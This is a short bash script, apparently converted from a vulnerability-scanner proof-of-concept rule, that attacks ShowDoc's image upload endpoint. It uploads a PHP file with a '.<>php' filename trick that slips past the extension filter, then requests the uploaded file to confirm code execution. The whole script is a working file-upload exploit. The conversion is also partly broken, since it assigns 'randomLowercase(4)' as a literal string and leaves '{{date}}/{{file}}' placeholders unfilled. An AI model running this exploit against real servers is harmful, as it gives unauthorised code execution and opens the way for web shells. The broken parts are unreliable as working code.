#!/bin/bash
# Converted from pocs\showdoc-uploadfile.yml

r1="randomLowercase(4)"
r2="randomLowercase(4)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/index.php?s=/home/page/uploadImg" "Content-Type:multipart/form-data; boundary=--------------------------835846770881083140190633" "----------------------------835846770881083140190633
Content-Disposition: form-data; name=\"editormd-image-file\"; filename=\"$r1.<>php\"
Content-Type: text/plain

<?php echo \"$r2\"; unlink(__FILE__); ?>
----------------------------835846770881083140190633--
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/Public/Uploads/{{date}}/{{file}}"
